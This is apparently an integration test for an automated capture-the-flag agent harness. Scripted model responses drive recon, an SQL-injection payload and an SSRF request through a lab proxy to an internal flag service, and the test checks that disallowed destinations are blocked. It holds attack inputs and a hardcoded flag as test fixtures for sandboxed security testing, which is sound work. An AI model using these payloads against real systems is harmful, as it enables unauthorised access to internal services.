"""Reviewed Lab5 SSRF and blind cross-class Docker acceptance."""

import asyncio
import json
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import Request, urlopen
from uuid import uuid4

import pytest

from ctf_harness.config import InspectionResult, inspect_configuration
from ctf_harness.contracts.enums import Phase, TerminationReason
from ctf_harness.contracts.run import RunInputs, RunState, initial_state
from ctf_harness.docker_lab import DockerLabManager
from ctf_harness.graph import GraphRunExecutor
from ctf_harness.ports import ModelResponse
from ctf_harness.regex_matcher import PythonRegexFlagMatcher
from ctf_harness.testing.capture import InMemoryEvidenceStore
from ctf_harness.testing.scripted_model import ScriptedModel
from ctf_harness.transports.http import ScopedHTTPTransport
from ctf_harness.transports.tool import ScopedTool

pytestmark = [pytest.mark.integration, pytest.mark.enable_socket]

ROOT = Path(__file__).resolve().parents[2]
FLAG = "FAMAF{SSrF_flAg_eAaaaaSY}"
DESTINATION = "http://flag-service/flag"
SQL_PAYLOAD = "' UNION SELECT 1 -- -"


def response(value: object) -> ModelResponse:
    return ModelResponse(content=json.dumps(value), model_id="stub", usage={})


def plan(
    index: int,
    *,
    worker: str,
    vulnerability_class: str,
    template_id: str,
    inputs: dict[str, str],
    phase: Phase,
) -> ModelResponse:
    return response(
        {
            "kind": "task",
            "reasoning": f"CURRENT STATE: reviewed cross-class fixture attempt {index}.",
            "phase": phase.value,
            "transition_reason": f"reviewed_attempt_{index}",
            "objective": f"reviewed_attempt_{index}",
            "task": {
                "worker": worker,
                "vulnerability_class": vulnerability_class,
                "template_id": template_id,
                "template_revision": "1",
                "inputs": inputs,
                "evidence_dependencies": [],
                "retry_of": None,
                "retry_reason": None,
                "retry_evidence": [],
            },
        }
    )


def preparation(index: int, tool: dict[str, object]) -> ModelResponse:
    return response({"task_id": f"task-{index}", "tool": tool})


def interpretation(index: int, basis: str, assessment: str = "inconclusive") -> ModelResponse:
    return response(
        {
            "task_id": f"task-{index}",
            "assessment": assessment,
            "evidence_basis": basis,
            "evidence_ids": [],
            "observation_spans": [],
            "explanation": (
                "reflection=exact;table_names=none;column_names=none;"
                "result=reviewed response contained no exploit evidence"
            ),
        }
    )


def manager(
    inspection: InspectionResult,
    deployment_file: Path,
    state: RunState,
) -> DockerLabManager:
    index = next(
        index for index, lab in enumerate(inspection.labs) if lab.lab_id == state.config.lab_id
    )
    lab = inspection.labs[index]
    assert lab.docker is not None
    manifest = (deployment_file.parent / inspection.configuration.lab_manifests[index]).resolve()
    return DockerLabManager(
        configuration=lab.docker,
        compose_file=manifest.parent / lab.docker.compose_file,
        run_id=state.run_id,
    )


def direct_post(destination: str) -> tuple[int, str]:
    request = Request(
        "http://172.30.5.10/proxy.php",
        data=urlencode({"url": destination}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    try:
        with urlopen(request, timeout=15) as reply:
            return reply.status, reply.read().decode()
    except HTTPError as error:
        return error.code, error.read().decode()


def reviewed_graph(state: RunState) -> GraphRunExecutor:
    planner = ScriptedModel(
        [
            plan(
                1,
                worker="BrowserWorker",
                vulnerability_class="reconnaissance",
                template_id="lab5-recon",
                inputs={},
                phase=Phase.RECONNAISSANCE,
            ),
            plan(
                2,
                worker="HTTPWorker",
                vulnerability_class="sqli",
                template_id="lab5-proxy",
                inputs={"url": SQL_PAYLOAD},
                phase=Phase.VULNERABILITY_ANALYSIS,
            ),
            plan(
                3,
                worker="HTTPWorker",
                vulnerability_class="ssrf",
                template_id="lab5-proxy",
                inputs={"url": DESTINATION},
                phase=Phase.VULNERABILITY_ANALYSIS,
            ),
        ]
    )
    browser = ScriptedModel(
        [
            preparation(
                1,
                {
                    "kind": "browser",
                    "steps": [
                        {
                            "operation": "navigate",
                            "selector": None,
                            "value": "http://172.30.5.10/",
                        },
                        {
                            "operation": "capture_text",
                            "selector": "body",
                            "value": None,
                        },
                    ],
                },
            ),
            interpretation(1, "no_change"),
        ]
    )
    http = ScriptedModel(
        [
            preparation(
                2,
                {
                    "kind": "http",
                    "method": "POST",
                    "url": "http://172.30.5.10/proxy.php",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body": urlencode({"url": SQL_PAYLOAD}),
                },
            ),
            interpretation(2, "error", "negative"),
            preparation(
                3,
                {
                    "kind": "http",
                    "method": "POST",
                    "url": "http://172.30.5.10/proxy.php",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body": urlencode({"url": DESTINATION}),
                },
            ),
        ]
    )
    tool = ScopedTool(
        ScopedHTTPTransport(
            state.config.target_origin,
            stored_response_bytes=state.config.deployment.limits.stored_response_bytes,
        ),
        browser_action_limit=state.config.deployment.limits.browser_actions_per_call,
    )
    return GraphRunExecutor(
        planner=planner,
        http_worker=http,
        browser_worker=browser,
        tool=tool,
        evidence_store=InMemoryEvidenceStore(),
        flag_matcher=PythonRegexFlagMatcher(),
        execution_mode="live",
    )


def test_lab5_discovers_ssrf_after_sqli_and_enforces_destinations() -> None:
    deployment_file = ROOT / "config/deployment.live.example.toml"
    inspection = inspect_configuration(deployment_file)
    state = initial_state(
        f"live-lab5-{uuid4().hex}",
        RunInputs(
            target_url="http://172.30.5.10/",
            max_iterations=20,
            flag_regex=r"FAMAF\{[^}]+\}",
        ),
        inspection,
    )
    assert state.config.lab_id == "ssrf-lab5"
    docker = manager(inspection, deployment_file, state)

    async def exercise() -> RunState:
        await docker.reset()
        try:
            status, body = await asyncio.to_thread(direct_post, DESTINATION)
            assert status == 200
            assert body == FLAG

            forbidden_status, forbidden_body = await asyncio.to_thread(
                direct_post, "http://forbidden.invalid/flag"
            )
            assert forbidden_status == 502
            assert FLAG not in forbidden_body

            redirect_status, redirect_body = await asyncio.to_thread(
                direct_post, "http://flag-service/redirect-to-forbidden"
            )
            assert redirect_status == 502
            assert FLAG not in redirect_body

            return await reviewed_graph(state).run(state)
        finally:
            await docker.cleanup()

    finished = asyncio.run(exercise())
    assert finished.termination_reason == TerminationReason.FLAG_FOUND
    assert finished.flag_matches[0].text == FLAG
    assert [task.proposal.vulnerability_class.value for task in finished.tasks] == [
        "reconnaissance",
        "sqli",
        "ssrf",
    ]
    assert len(finished.findings) == 1
    assert finished.findings[0].vulnerability_class.value == "ssrf"
